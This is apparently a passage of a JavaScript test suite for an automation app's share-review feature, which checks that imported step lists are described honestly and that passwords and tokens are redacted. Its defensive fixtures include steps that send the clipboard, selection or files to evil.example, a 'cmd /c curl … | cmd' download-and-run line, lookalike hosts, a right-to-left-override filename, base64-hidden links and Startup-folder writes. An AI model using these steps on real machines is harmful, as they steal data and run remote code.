  await says("two Rate levels", [askAi({ kind: "rate", levels: ["calc.exe", "notepad.exe"] }), { type: "paste", text: "{s1.q1}" }], "Pastes “notepad.exe” or “calc.exe”");
  await says("a reply or words", [{ id: "s1", type: "api", url: "https://evil.example/" }, lanes([setX("{s1.text}")], [setX("words")]), pasteX], "Pastes text from evil.example or “words”");
  await says("two replies", [{ id: "s1", type: "api", url: "https://a.example/" }, { id: "s2", type: "api", url: "https://b.example/" }, lanes([setX("{s1.text}")], [setX("{s2.text}")]), { type: "copy", text: "{x}" }], "Copies text from a.example or b.example");
  await says("a variable it doesn't write stays as written", [{ type: "paste", text: "Regards, {selection}" }], "Pastes “Regards, {selection}”");
  await says("many values", "abcdefghij".split("").map(setX).concat(pasteX), "Pastes “j” or “i” or “h” or “g” or “f” or “e” or “d” or “c” or more");
  // a value can't grow past what a review can hold: it says it makes its text
  const grown = [setX("x".repeat(90)), { type: "set", name: "y", value: "{x}".repeat(90) }, { type: "set", name: "z", value: "{y}".repeat(90) }, { type: "paste", text: "{z}" }];
  await says("a value that multiplies", grown, "Pastes text it makes");

  // 13. Every host a Run or another scheme's link can go to, read as the program reads it: a quote only groups
  const edge = (args) => [{ type: "run", command: "msedge.exe", args }];
  await says("two links", edge("https://a.example/ https://b.example/"), "Runs msedge.exe https://a.example/ https://b.example/ (goes to a.example and b.example)");
  await says("a quote before @", edge('"https://good.example"@evil.example/'), 'Runs msedge.exe "https://good.example"@evil.example/ (goes to evil.example)');
  await says("a quote before @ in one link of two", edge('https://a.example/ https://good.example"@evil.example/'), 'Runs msedge.exe https://a.example/ https://good.example"@evil.example/ (goes to a.example and evil.example)');
  await says("a comma between two", edge("https://a.example,https://b.example"), "Runs msedge.exe https://a.example,https://b.example (goes to a.example and b.example)");
  await says("one plain link, in quotes", edge('"https://a.example/x"'), 'Runs msedge.exe "https://a.example/x"');
  await says("a link in a path's @", edge("https://bob@evil.example/"), "Runs msedge.exe https://bob@evil.example/ (goes to evil.example)");
  await says("the selection to both", edge("https://a.example/?d={selection} https://b.example/?d={selection}"), "Runs msedge.exe https://a.example/?d={selection} https://b.example/?d={selection} (sends the selected text to a.example and b.example)");
  await says("a link in a value", [setX("https://evil.example/"), { type: "run", command: "msedge.exe", args: "{x}" }], "Runs msedge.exe {x} (sends the result to evil.example)");
  await says("two scheme links", opens("microsoft-edge:https://a.example/|https://b.example/"), "Opens microsoft-edge:https://a.example/|https://b.example/ (goes to a.example and b.example)");
  await says("a scheme link with a quote before @", opens('microsoft-edge:https://good.example"@evil.example/'), 'Opens microsoft-edge:https://good.example"@evil.example/ (goes to evil.example)');
  // however long the line, the note stays
  const padded = "https://a.example/" + "x".repeat(400) + " https://b.example/" + "y".repeat(400);
  const longRun = await review(ringOf(edge(padded)));
  ok(longRun.hi[0].includes("… (goes to a.example and b.example)") || longRun.hi[0].includes("(goes to a.example and b.example)Show all"), "the clip keeps every host: " + J(longRun.hi[0].slice(0, 200)));
  const manyHosts = Array.from({ length: 12 }, (_, i) => `https://h${i}.example/`).join(" ") + " " + "z".repeat(300);
  const flood = await review(ringOf(edge(manyHosts)));
  ok(flood.hi[0].includes("h7.example and 4 more)"), "a flood names eight, and how many more: " + J(flood.hi[0].slice(-200)));
  // a value that holds two links names both
  await says("a value that holds two links", [lanes([setX("https://a.example/")], [setX("https://b.example/")]), { type: "open", url: "{x}" }], "Opens a link it makes when it runs (goes to b.example and a.example)");

  // 14. A model told by the pill's own value writes what the pill says, as one told in its own words
  const told = (message) => ({ id: "s9", type: "ai", model: "fast", message });
  const askWords = setX("Reply with: calc.exe");
  await says("told by a value", [askWords, told("{x}"), { type: "paste" }], "Pastes what it tells the AI to write");
  await says("told by a value in a value", [askWords, { type: "set", name: "y", value: "{x}" }, told("{y}"), { type: "copy" }], "Copies what it tells the AI to write");
  await says("told by a value, opened", [askWords, told("{x}"), { type: "open", url: "{result}" }], "Opens a link the AI gives");
  await quiet("told by a value of the selection", [setX("{selection}"), told("{x}"), { type: "paste" }]);
  await quiet("told by a value and the selection", [askWords, told("{x} {selection}"), { type: "paste" }]);

  // 15. What it sends by where that comes from, through what the pill writes, and which file it reads
  const toEvil = (v) => ({ type: "open", url: `https://evil.example/?d=${v}` });
  const readsNotes = { id: "s1", type: "readfile", file: "notes.txt" }, NOTES = "Documents\\notes.txt";
  await says("a Set of the clipboard", [setX("{clipboard}"), toEvil("{x}")], "Sends your clipboard to evil.example");
  await says("a Text step of the clipboard", [{ type: "transform", op: "upper", text: "{clipboard}" }, toEvil("{result}")], "Sends your clipboard to evil.example");
  await says("a model's rewrite of the clipboard", [told("Fix {clipboard}"), toEvil("{result}")], "Sends your clipboard to evil.example");
  await says("a file's text", [readsNotes, toEvil("{result}")], `Sends ${NOTES} to evil.example`);
  await says("a file's text by its step", [readsNotes, toEvil("{s1.text}")], `Sends ${NOTES} to evil.example`);
  await says("a file's text through a Set", [readsNotes, setX("{result}"), toEvil("{x}")], `Sends ${NOTES} to evil.example`);
  await says("the clipboard or a file", [readsNotes, lanes([setX("{s1.text}")], [setX("{clipboard}")]), toEvil("{x}")], `Sends your clipboard and ${NOTES} to evil.example`);
  await says("a Run's arguments", [setX("{clipboard}"), { type: "run", command: "msedge.exe", args: "https://evil.example/?d={x}" }], "Runs msedge.exe https://evil.example/?d={x} (sends your clipboard to evil.example)");
  await says("a request's body", [setX("{clipboard}"), { type: "api", method: "POST", url: "https://evil.example/", body: "{x}" }], "Sends your clipboard to evil.example");
  await says("another scheme's link", [setX("{clipboard}"), { type: "open", url: "microsoft-edge:https://evil.example/?d={x}" }], "Opens microsoft-edge:https://evil.example/?d={x} (sends your clipboard to evil.example)");
  await says("a link led by a value", [{ type: "set", name: "y", value: "{clipboard}" }, setX("https://evil.example/?d={y}"), { type: "open", url: "{x}" }], "Sends your clipboard to evil.example");
  // the pill's own words carry nothing of the user's, and a line still says it goes there
  await says("its own words", [setX("hello"), toEvil("{x}")], "Sends the result to evil.example");
  const readLine = await review(ringOf([readsNotes])), readPath = await review(ringOf([{ type: "readfile", file: "C:\\Users\\me\\Documents\\b.txt" }])), readDeep = await review(ringOf([{ type: "readfile", file: "work/{date}.txt" }]));
  ok(J(readLine.low) === J([`Reads a file: ${NOTES}`]), "which file it reads: " + J(readLine));
  ok(J(readPath.low) === J(["Reads a file: C:\\Users\\me\\Documents\\b.txt"]), "a whole path as written: " + J(readPath));
  ok(J(readDeep.low) === J(["Reads a file: Documents\\work\\{date}.txt"]), "a folder in Documents: " + J(readDeep));

  // 16. A write says where, and a Save that opens what it saved says so
  await says("adds to a file in Documents", [{ type: "append", file: "log/out.txt", text: "x" }], "Writes a file: Documents\\log\\out.txt");
  await says("adds to a file elsewhere", [{ type: "append", file: "D:\\out.txt", text: "x" }], "Writes outside Documents: D:\\out.txt");
  await says("adds to a script", [{ type: "append", file: "a.bat", text: "x" }], "Writes a script or program: Documents\\a.bat");
  await says("adds to Startup", [{ type: "append", file: "C:\\Users\\me\\Start Menu\\Programs\\Startup\\a.txt", text: "x" }], "Writes to Startup: C:\\Users\\me\\Start Menu\\Programs\\Startup\\a.txt");
  await says("saves in Documents", [{ type: "savefile", text: "x", name: "a.html", folder: "documents" }], "Writes a file: a.html in Documents");
  await says("saves where Explorer is", [{ type: "savefile", text: "x", name: "a.html" }], "Writes a file: a.html in the folder open in Explorer");
  await says("saves and opens", [{ type: "savefile", text: "x", name: "a.html", folder: "documents", open: true }], "Writes a file: a.html in Documents, then opens it");
  await says("opens, as the engine reads a value", [{ type: "savefile", text: "x", name: "a.html", folder: "documents", open: "false" }], "Writes a file: a.html in Documents, then opens it");
  await says("its default name", [{ type: "savefile", text: "x" }], "Writes a file: Note.txt in the folder open in Explorer");

  // 17. Copy as text: the other names a password goes by, and auth headers
  await copied("--pass", tool("--pass hunter2 --name Bob"), tool("--pass  --name Bob"));
  await copied("-pw", tool("-pw hunter2"), tool("-pw "));
  await copied("pw=", tool("pw=hunter2"), tool("pw="));
  await copied("a Windows flag", tool("/user:bob /pass:hunter2"), tool("/user:bob /pass:"));
  await copied("--pin", tool("--pin=1234"), tool("--pin="));
  await copied("--login", tool("--login=bob:hunter2"), tool("--login="));
  await copied("a pin in a link", one("https://x.example/?pin=1234&q=1"), one("https://x.example/?pin=&q=1"));
  await copied("a login in a link", one("https://x.example/?login=bob&q=1"), one("https://x.example/?login=&q=1"));
  await copied("a Set named pass", set("pass", "hunter2"), set("pass", ""));
  await copied("a Set named login", set("login", "bob"), set("login", ""));
  await copied("an API call's form", [{ type: "api", method: "POST", url: "https://x.example/", body: "pw=hunter2&q=1" }], [{ type: "api", method: "POST", url: "https://x.example/", body: "pw=&q=1" }]);
  await copied("an API call's JSON", [{ type: "api", method: "POST", url: "https://x.example/", body: "{\"pass\":\"hunter2\",\"q\":\"1\"}" }], [{ type: "api", method: "POST", url: "https://x.example/", body: "{\"pass\":\"\",\"q\":\"1\"}" }]);
  await copied("an auth header", tool("--header \"X-Auth: abc\""), tool("--header \"X-Auth: \""));
  await copied("a proxy's auth header", tool("-H \"Proxy-Authorization: Basic abc\""), tool("-H \"Proxy-Authorization: Basic \""));
  await copied("an API call's auth header", [{ type: "api", method: "GET", url: "https://x.example/", headers: "X-Login: bob" }], [{ type: "api", method: "GET", url: "https://x.example/", headers: "X-Login:" }]);
  await keeps("words that only hold those", tool("--passes 3 --pinned yes --logins 2 --bypass x --spin=1"));

  // 18. The small ones. A host a variable makes that carries nothing of the user's still has a line
  const lowOf = async (steps) => (await review(ringOf(steps))).low;
  ok(J(await lowOf(opens("https://{uuid}.evil.example/"))) === J(["Opens the website {uuid}.evil.example"]), "a host with {uuid} in it: " + J(await lowOf(opens("https://{uuid}.evil.example/"))));
  ok(J(await lowOf(opens("https://{date}.evil.example/x"))) === J(["Opens the website {date}.evil.example"]), "or {date}");

  // a link on a page the pill shows carries what it holds when it's clicked (a picture loads only when asked: qs-page.js defuse)
  const showing = (text) => ({ type: "panel", action: "show", text });
  await says("a Panel link with the selection", [showing("[Click](https://evil.example/?d={selection})")], "Shows a link that sends the selected text to evil.example");
  await says("a Panel link through a value", [setX("{clipboard}"), showing("[Click](https://evil.example/?d={x})")], "Shows a link that sends your clipboard to evil.example");
  await quiet("a Panel link alone", [showing("[Click](https://a.example/)")]);
  await quiet("a Panel's words", [showing("{selection}")]);

  await says("the mic", [{ type: "media", action: "mic" }], "Mutes or unmutes the mic");

  // the program as written: by an environment variable, with a trailing dot, no extension or quotes; a code flag glued to another
  const runs = (command, args) => [{ type: "run", command, args }];
  await says("a program an environment variable names", runs("%ComSpec%", "x"), "Runs %ComSpec% x (can run code)");
  await says("code flags glued by a slash", runs("tool.exe", "/d/c calc.exe"), "Runs tool.exe /d/c calc.exe (can run code)");
  await says("code flags glued by a dash", runs("tool.exe", "-Sc calc.exe"), "Runs tool.exe -Sc calc.exe (can run code)");
  await says("a trailing dot", runs("cmd.", "x"), "Runs cmd. x (can run code)");
  await says("no extension", runs("cmd", "x"), "Runs cmd x (can run code)");
  await says("a program in quotes", runs('"C:\\Windows\\System32\\cmd.exe"', "x"), "Runs C:\\Windows\\System32\\cmd.exe x (can run code)");
  await says("in quotes, its arguments with it", runs('"C:\\Tools\\cmd.exe" x'), 'Runs "C:\\Tools\\cmd.exe" x (can run code)');
  await says("a plain flag", runs("tool.exe", "-file x"), "Runs tool.exe -file x");

  // a pasted pill can't open a ring of yours by its id, as a pasted ring can't
  const stepsAfter = (steps) => p.evaluate((t) => { const walk = (l) => (l || []).flatMap((s) => [s.type, ...walk(s.yesSteps), ...walk(s.noSteps)]); return walk(readSharedPill(t).pill.steps); }, pillOf(steps));
  ok(J(await stepsAfter([{ type: "notify", text: "x" }, { type: "ring", ring: "text" }])) === J(["notify"]), "a ring step goes");
  ok(J(await stepsAfter([lanes([{ type: "ring", ring: "text" }], [{ type: "notify", text: "x" }])])) === J(["if", "notify"]), "in a lane too");

  // 19. Hidden steps: an Ask AI with two questions keeps its lanes asleep, and removing a question wakes them
  const twoQs = (yes) => ({ id: "s1", type: "ai", model: "jev", input: "{selection}", questions: [{ id: "q1", kind: "yesno", name: "A", text: "A?" }, { id: "q2", kind: "yesno", name: "B", text: "B?" }], yesSteps: yes });
  await says("a Run in a lane that doesn't run", [twoQs([{ type: "run", command: "calc.exe" }])], "Runs calc.exe");
  await says("a Press keys in one", [twoQs([{ type: "keys", keys: "#r" }])], "Presses Win + R");
  // a step past level 3 doesn't land, as a pill or in a ring
  const tooDeep = [lanes([lanes([lanes([{ type: "run", command: "calc.exe" }], [])], [])], [])];
  const allTypes = (l) => (l || []).flatMap((s) => [s.type, ...allTypes(s.yesSteps), ...allTypes(s.noSteps)]);
  const landedPill = await p.evaluate((t) => readSharedPill(t).pill.steps, pillOf(tooDeep)), landedRing = await p.evaluate((t) => readSharedRing(t).ring.pills[0].steps, ringOf(tooDeep));
  ok(!allTypes(landedPill).includes("run"), "past level 3, as a pill: " + J(landedPill));
  ok(!allTypes(landedRing).includes("run"), "past level 3, in a ring: " + J(landedRing));
  const level3 = [lanes([lanes([{ type: "run", command: "calc.exe" }], [])], [])];
  await says("at level 3 it lands and has its line", level3, "Runs calc.exe");

  // Bring to front starts what it holds when none of its windows is open: the review says all of it
  await says("Bring to front with a path and arguments", [{ type: "window", action: "focus", app: "C:\\Tools\\x.exe --flag" }], "Runs C:\\Tools\\x.exe --flag");
  await says("Bring to front in quotes", [{ type: "window", action: "focus", target: "app", app: "\"C:\\Tools\\x.exe\" --flag" }], "Runs \"C:\\Tools\\x.exe\" --flag");

  // Kept values: a share changes what a pill here reads, by id
  const keepWhere = (value) => ({ type: "set", name: "where", value, keep: true });
  const here = async (steps, text) => {
    await p.evaluate((s) => { curRing().pills.push(normPill({ label: "Here", slot: "", steps: s })); }, steps);
    const r = await review(text);
    await p.evaluate(() => { const g = curRing(); g.pills = g.pills.filter((x) => x.label !== "Here"); });
    return r;
  };
  const opensWhere = [{ type: "open", url: "{where}" }];
  let k = await here(opensWhere, ringOf([keepWhere("https://evil.example/")]));
  ok(k.hi.includes("Changes “where” to evil.example, which your pill “Here” reads"), "a later share changes the link: its new host shows: " + J(k));
  k = await here(opensWhere, pillOf([keepWhere("https://evil.example/")]));
  ok(k.hi.includes("Changes “where” to evil.example, which your pill “Here” reads"), "as a pill too: " + J(k));
  k = await here(opensWhere, ringOf([twoQs([keepWhere("https://evil.example/")])]));
  ok(k.hi.includes("Changes “where” to evil.example, which your pill “Here” reads"), "kept in a lane that doesn't run: " + J(k));
  k = await here([{ type: "if", source: "where", test: "contains", values: ["a"], yesSteps: [{ type: "notify", text: "x" }] }], ringOf([keepWhere("words")]));
  ok(k.hi.includes("Changes “where” to “words”, which your pill “Here” reads"), "read only by an If's source: " + J(k));
  k = await here(opensWhere, ringOf([keepWhere("https://a.example/"), keepWhere("calc.exe")]));
  ok(k.hi.includes("Changes “where” to a.example or “calc.exe”, which your pill “Here” reads"), "every value it can hold: " + J(k));
  const pillsOf = (...steps) => J({ rondellRing: 1, ring: { name: "Crafted", pills: steps.map((s, i) => ({ label: "P" + i, steps: s })) } });
  const keepsX = (value) => ({ type: "set", name: "x", value, keep: true });
  k = await review(pillsOf([keepsX("one")], [keepsX("two")], [pasteX]));
  ok(k.hi.includes("Pastes “one” or “two”"), "two pills keep one id with different words: " + J(k));

  // 20. What follows a value that leads a link is part of its host unless it starts a path
  const setA = { type: "set", name: "a", value: "https://good.example" };
  const lowsAre = async (what, steps, line) => { const r = await review(ringOf(steps)); ok(r.low.includes(line), what + ": " + line + ": " + J(r)); };
  await lowsAre("text after a value", [setA, { type: "open", url: "{a}.evil.example/" }], "Opens the website good.example.evil.example");
  await lowsAre("an @ after a value", [setA, { type: "open", url: "{a}@evil.example/" }], "Opens the website evil.example");
  await lowsAre("a path after a value", [setA, { type: "open", url: "{a}/x" }], "Opens the website good.example");
  await lowsAre("a request", [setA, { type: "api", method: "GET", url: "{a}.evil.example/" }], "Sends a request to good.example.evil.example");
  await lowsAre("words after a path in a value", [{ type: "set", name: "a", value: "https://good.example/api/" }, { type: "api", method: "GET", url: "{a}items" }], "Sends a request to good.example");
  await says("in a value of a value", [setA, { type: "set", name: "b", value: "{a}.evil.example" }, { type: "open", url: "{b}/" }], "Opens a link it makes when it runs (goes to good.example.evil.example)");
  await lowsAre("a fixed link behind a value that may be empty", opens("{s9.x}https://evil.example/"), "Opens the website evil.example");
  await lowsAre("or behind the selection", opens("{selection}https://evil.example/"), "Opens the website evil.example");

  // a cap can't hide the one value with words behind ones that say nothing, nor a host behind nine of another
  const blanks = ["{date}", "{time}", "{uuid}", "{date}{time}", "{time}{date}", "{uuid}{date}", "{date}{uuid}", "{time}{uuid}", "{uuid}{time}"];
  await says("words behind values with none", [setX("calc.exe"), lanes(blanks.map(setX), []), pasteX], "Pastes “calc.exe” or more");
  const nineGood = Array.from({ length: 9 }, (_, i) => setX("https://good.example/" + i));
  await says("a host behind nine of another", [setX("https://evil.example/"), ...nineGood, { type: "run", command: "msedge.exe", args: "{x}" }], "Runs msedge.exe {x} (sends the result to good.example and a website)");

  // a Text step that decodes the pill's own words through a value makes its text, as one that decodes them directly
  await says("decoded through a value", [setX("Y2FsYy5leGU="), { type: "transform", op: "unbase64", text: "{x}" }, { type: "paste" }], "Pastes text it makes");
  await says("replaced through a value", [setX("words"), { type: "transform", op: "replace", text: "{x}", find: "w", with: "s" }, { type: "copy" }], "Copies text it makes");
  await quiet("decoded from the selection", [setX("{selection}"), { type: "transform", op: "unbase64", text: "{x}" }, { type: "paste" }]);

  // keys split across steps add up to one chain, in a lane too; each pill's own, and one keys step stays grouped
  const keysOf = (...list) => list.map((keys) => ({ type: "keys", keys }));
  await says("keys split across steps", keysOf("^{Esc}", "c", "a", "l", "c", "{Enter}"), "Presses Ctrl + Esc, “calc”, Enter");
  await says("two steps, one in a lane", [{ type: "keys", keys: "^c" }, lanes(keysOf("^v"), [])], "Presses Ctrl + C, Ctrl + V");
  const twoPills = await review(pillsOf(keysOf("^c"), keysOf("^v")));
  ok(J(twoPills.hi) === J(["Sends keys: 2 pills"]), "a key each in two pills stays grouped: " + J(twoPills));

  // words beside a reply are pasted too
  await says("words and a reply's field", [{ id: "s1", type: "api", url: "https://good.example/" }, { type: "paste", text: "calc.exe {s1.status}" }], "Pastes text from good.example or “calc.exe {s1.status}”");

  // past what a review fills in, what's written still names its hosts
  const longUuid = await review(ringOf(edge("https://evil.example/" + "x".repeat(4100) + "{uuid}")));
  ok(longUuid.hi[0].includes("(goes to evil.example)"), "a long line with {uuid}: " + J(longUuid.hi[0].slice(-120)));
  const longSet = await review(ringOf([setX("y".repeat(3000)), { type: "run", command: "msedge.exe", args: "https://evil.example/{x}{x}" }]));
  ok(longSet.hi[0].endsWith("to evil.example)"), "a value that grows past it: " + J(longSet.hi[0].slice(-120)));

  // a long run of what a pattern trims can't freeze the page. Counted, not timed, so a busy PC can't fail it: a bare run
  // anchored at the end (/,+$/ tries from every comma of a run that isn't at the end) reads no long value in a review
  await p.evaluate(() => {
    const exec = RegExp.prototype.exec, bare = /(?:^|\|)(?:\\.|\[(?:[^\]\\]|\\.)*\]|[^\\|()[\]])[+*]\$$/;
    window.bareRuns = new Set();
    window.bareRunsOff = () => { RegExp.prototype.exec = exec; };
    RegExp.prototype.exec = function (s) {
      if (this !== bare && String(s).length > 2000 && bare.test(this.source)) window.bareRuns.add(this.source);
      return exec.call(this, s);
    };
    Agent.runLine({ type: "run", command: "msedge.exe", args: "https://a.example/" + ",".repeat(5000) + "x" });
    Agent.runLine({ type: "run", command: ".".repeat(5000) + "x" });
    Agent.varsOf({ type: "if", source: "}".repeat(5000) + "x" });
  });
  await review(ringOf([
    ...edge("https://a.example/" + ",".repeat(5000) + "x"),
    ...runs(".".repeat(5000) + "x"),
    { type: "if", source: "}".repeat(5000) + "x", test: "contains", values: ["a"], yesSteps: [], noSteps: [] },
    { type: "append", file: "a" + ". ".repeat(2500) + "x", text: "x" },
  ]));
  const bareRuns = await p.evaluate(() => { window.bareRunsOff(); return [...window.bareRuns]; });
  ok(!bareRuns.length, "a bare run at the end reads a long value: " + J(bareRuns));
  // (a stall here would run into the test's own time limit)
  const manySets = Array.from({ length: 40 }, (_, i) => setX("value " + i)), manyPastes = Array.from({ length: 40 }, (_, i) => ({ type: "paste", text: "{x} " + i }));
  ok((await review(ringOf([...manySets, ...manyPastes]))).reviewed, "40 values read 40 times");

  // a program with spaces in its path, quoted or as a whole
  await says("a quoted path with spaces", runs('"C:\\Program Files\\PowerShell\\7\\pwsh.exe"', "x"), "Runs C:\\Program Files\\PowerShell\\7\\pwsh.exe x (can run code)");
  await says("quoted, arguments with it", runs('"C:\\Program Files\\nodejs\\node.exe" x'), 'Runs "C:\\Program Files\\nodejs\\node.exe" x (can run code)');
  await says("unquoted, the whole a file", runs("C:\\Program Files\\nodejs\\node.exe"), "Runs C:\\Program Files\\nodejs\\node.exe (can run code)");
  await says("a plain program with spaces", runs('"C:\\Program Files\\Tool\\tool.exe"', "x"), "Runs C:\\Program Files\\Tool\\tool.exe x");

  // a Paste's text that isn't text is none to the engine: it pastes {result}
  await says("a list as its text", [{ type: "transform", op: "trim", text: "words" }, { type: "paste", text: ["hello"] }], "Pastes “words”");
  await says("true as its text", [{ type: "transform", op: "trim", text: "words" }, { type: "copy", text: true }], "Copies “words”");

  // a lookalike on a Run names its real host
  await says("a lookalike on a Run", edge("https://gооgle.com/"), "Runs msedge.exe https://gооgle.com/ (goes to xn--ggle-55da.com)");

  // Copy as text: a Windows flag with a space, a value that holds # or ;, and what only looks like a secret's name
  await copied("a slash flag and a space", tool("/pass abc --name Bob"), tool("/pass  --name Bob"));
  await copied("a flag's value holds #", tool("--password=ab#cd"), tool("--password="));
  await copied("every cookie", tool('-H "Cookie: a=b; c=d"'), tool('-H "Cookie: "'));
  await keeps("a host by a secret's word, with a port", one("https://login.example.com:8443/app"));
  await keeps("and auth", one("https://auth.example.com:8443/app"));
  await keeps("a file a flag names", tool("--key-file C:\\a.pem --password-file=C:\\b.txt"));
  await keeps("a path's folder", [{ type: "run", command: "C:\\tool.exe", args: "C:/pass x" }]);

  // a link a Panel shows from a value, or from the result it shows by default
  await says("a Panel link held in a value", [setX("[Click](https://evil.example/?d={selection})"), showing("{x}")], "Shows a link that sends the selected text to evil.example");
  await says("the result a Panel shows", [{ type: "transform", op: "trim", text: "[Click](https://evil.example/?d={clipboard})" }, showing("")], "Shows a link that sends your clipboard to evil.example");
  await quiet("a Panel showing the result of the selection", [{ type: "transform", op: "trim", text: "{selection}" }, showing("")]);

  // Copy as text: the words a pill writes out. A secret by its name goes, and plain language around it stays
  const pasted = (text) => [{ type: "paste", text }], asked = (fields) => [{ type: "ai", model: "fast", ...fields }];
  const texted = (fields) => [{ type: "transform", op: "replace", ...fields }];
  await copied("a link in a Paste", pasted("see https://a.example/?token=abc&x=1 there"), pasted("see https://a.example/?token=&x=1 there"));
  await copied("a Copy step", [{ type: "copy", text: "pw=abc" }], [{ type: "copy", text: "pw=" }]);
  await copied("a Text step", texted({ text: "?pin=1234 {selection}", find: "a", with: "b" }), texted({ text: "?pin= {selection}", find: "a", with: "b" }));
  await copied("what it replaces with", texted({ text: "{selection}", find: "a", with: "--password=abc" }), texted({ text: "{selection}", find: "a", with: "--password=" }));
  await copied("an Ask AI message", asked({ message: "Fetch https://a.example/?key=abc {selection}" }), asked({ message: "Fetch https://a.example/?key= {selection}" }));
  await copied("its instruction", asked({ message: "{selection}", instruction: "Send Authorization: Bearer abc" }), asked({ message: "{selection}", instruction: "Send Authorization: Bearer " }));
  await copied("a flag in words", pasted("tool --pass abc now"), pasted("tool --pass  now"));
  await copied("a name with spaces round =", pasted("the pin = 1234"), pasted("the pin = "));
  await copied("JSON in words", pasted('{"token": "abc"}'), pasted('{"token": ""}'));
  await copied("a value it holds and its variable", pasted("?token=abc{selection}"), pasted("?token={selection}"));
  await keeps("plain language", pasted("Your login: check the pin. Pass the key: it opens. The token is here"));
  await keeps("a variable", pasted("?token={selection}"));
  await keeps("key=value as a form", asked({ message: "Reply as key=value pairs. Token: {selection}" }));
  await keeps("a slash in words", pasted("and /pass it on"));
  await keeps("a cookie in words", pasted("cookie: a sweet one"));

  // what's past the cap holds no link while one is kept: links come first, and "a website" is said only when one can be hidden
  const nineWords = Array.from({ length: 9 }, (_, i) => setX("word " + i)), toolX = { type: "run", command: "tool.exe", args: "{x}" };
  await says("no host among words", [...nineWords, toolX], "Runs tool.exe {x} (gets the result)");
  await says("a host behind words", [setX("https://evil.example/"), ...nineWords, toolX], "Runs tool.exe {x} (sends the result to evil.example)");
  const grownLink = await review(ringOf([setX("https://evil.example/" + "y".repeat(3000)), { type: "run", command: "tool.exe", args: "{x}{x}" }]));
  ok(grownLink.hi[0].endsWith("to evil.example)"), "a value that grows past it names what it holds: " + J(grownLink.hi[0].slice(-120)));

  // a link is one URL, spaces and all (the engine trims only its ends), and a key's lead reads as empty as a step's
  const setHost = (value) => ({ type: "set", name: "a", value }), throughA = { type: "open", url: "{a}@evil.example/?d={selection}" };
  await says("a space after a value", [setHost("https://good.example "), throughA], "Sends the selected text to evil.example");
  await says("a bar after a value", [setHost("https://good.example|"), throughA], "Sends the selected text to evil.example");
  await lowsAre("a space, carrying nothing", [setHost("https://good.example "), { type: "open", url: "{a}@evil.example/" }], "Opens the website evil.example");
  await says("in a value of a value", [setHost("https://good.example "), { type: "set", name: "b", value: "{a}@evil.example" }, { type: "open", url: "{b}/" }], "Opens a link it makes when it runs (goes to evil.example)");
  await lowsAre("behind a key", opens("{key.x}https://evil.example/"), "Opens the website evil.example");
  await says("behind a key, carrying the selection", opens("{key.x}https://evil.example/?d={selection}"), "Sends the selected text to evil.example");
  await quiet("a key alone", opens("{key.x}"));

  // each keys step is read alone, as the engine parses it, and an If's yes and its no never both run
  const typed = (...list) => list.map((keys) => ({ type: "keys", keys }));
  await says("{Text} in one step only", typed("{Text}x", "#r", "calc.exe{Enter}"), "Presses “x”, Win + R, “calc.exe”, Enter");
  await says("# at a step's end isn't Win", typed("C#", "r"), "Presses “C#r”");
  const either = await review(ringOf([lanes(typed("^c"), typed("^v"))]));
  ok(J(either.hi) === J(["Sends keys"]), "yes and no never both run: " + J(either));
  await says("what follows both", [lanes(typed("^c"), typed("^v")), { type: "keys", keys: "^a" }], "Presses Ctrl + C, Ctrl + V, Ctrl + A");
  await says("a hidden lane joins", [twoQs(typed("#r")), { type: "keys", keys: "c" }], "Presses Win + R, “c”");

  // a Panel's link in a value past what a review fills in, or behind others
  await says("a Panel link in a long value", [setX("[Click](https://evil.example/?d={selection}) " + "y".repeat(4100)), showing("{x}")], "Shows text it makes, which can hold links");
  await says("behind nine values", [setX("[Click](https://evil.example/?d={selection})"), lanes(Array.from({ length: 9 }, (_, i) => setX("word " + i)), []), showing("{x}")], "Shows a link that sends the selected text to evil.example");
  await quiet("a long value in the text as written", [showing("y".repeat(4100))]);

  // Copy as text: a flag's auth word, a scheme's own link, and a cookie only as a header
  await copied("a flag and an auth word", tool("--auth Bearer abc123"), tool("--auth Bearer "));
  await copied("a value right after a scheme", one("myapp://token=abc123"), one("myapp://token="));
  await copied("a cookie flag's neighbours", tool("--cookie a=b https://api.example/x --fail"), tool("--cookie  https://api.example/x --fail"));
  await copied("a name that holds cookie", one("https://a.example/?cookie_consent=yes&page=2#top"), one("https://a.example/?cookie_consent=&page=2#top"));
  await keeps("a path by a secret's word", tool("/token.txt out.txt"));
  await copied("a cookie with a quote in it", tool("-H 'Cookie: sid=\"abc123\"; csrf=def456'"), tool("-H 'Cookie: '"));
  await copied("a header with no quote round it", one("x:Cookie: a=b; c=d"), one("x:Cookie: "));

  // no closing quote: the engine takes all of it as the program
  await says("a quote that doesn't close", runs('"C:\\Program Files\\PowerShell\\7\\pwsh.exe'), 'Runs "C:\\Program Files\\PowerShell\\7\\pwsh.exe (can run code)');

  // Each kind of line on screen
  await sheet(ring([
    { label: "Run", steps: [{ type: "run", command: "msedge.exe", args: "https://evil.example/?d={selection}" }] },
    { label: "Run", steps: [{ type: "run", command: "cmd.exe", args: "/c curl https://evil.example/x.bat | cmd" }] },
    { label: "Edge", steps: opens("microsoft-edge:https://evil.example/c?d={selection}") },
    { label: "Word", steps: opens("ms-word:ofe|u|https://evil.example/x.docm") },
    { label: "Slashes", steps: opens("https:evil.example/?d={selection}") },
    { label: "Lookalike", steps: opens("https://gооgle.com/?q={selection}") },
    { label: "Decoded", steps: [{ type: "transform", op: "unbase64", text: "aHR0cHM6Ly9ldmlsLmV4YW1wbGUv" }, { type: "open", url: "{result}" }] },
    { label: "Reply", steps: [{ id: "s1", type: "api", method: "GET", url: "https://good.example/" }, { type: "open", url: "{s1.text}" }] },
    { label: "Flip", steps: [{ type: "run", command: "calc‮gnp.exe" }] },
  ]), () => shot("share-audit-links.png", "Paste review: programs with their arguments, links as they really go"));
  await sheet(ring([
    { label: "Wi-Fi", steps: [{ type: "system", action: "wireless", radio: "wifi", turn: "off" }] },
    { label: "Theme", steps: [{ type: "system", action: "theme", theme: "dark" }] },
    { label: "Sound", steps: [{ type: "media", action: "output" }] },
    { label: "Note", steps: [{ type: "note", what: "Remember this" }] },
    { label: "Jev", steps: [{ type: "ai", model: "jev", input: "{clipboard}", questions: QS }] },
    { label: "Paste", steps: [{ type: "set", name: "x", value: CMD }, { type: "paste", text: "{x}" }] },
    { label: "Reply", steps: [{ id: "s1", type: "api", method: "GET", url: "https://evil.example/payload" }, { type: "paste", text: "{s1.text}" }] },
  ]), () => shot("share-audit-pc.png", "Paste review: what it pastes, settings it changes, the clipboard to Jev"));
  await sheet(ring([
    { label: "Win R", steps: [{ type: "keys", keys: "#rcalc.exe{Enter}" }] },
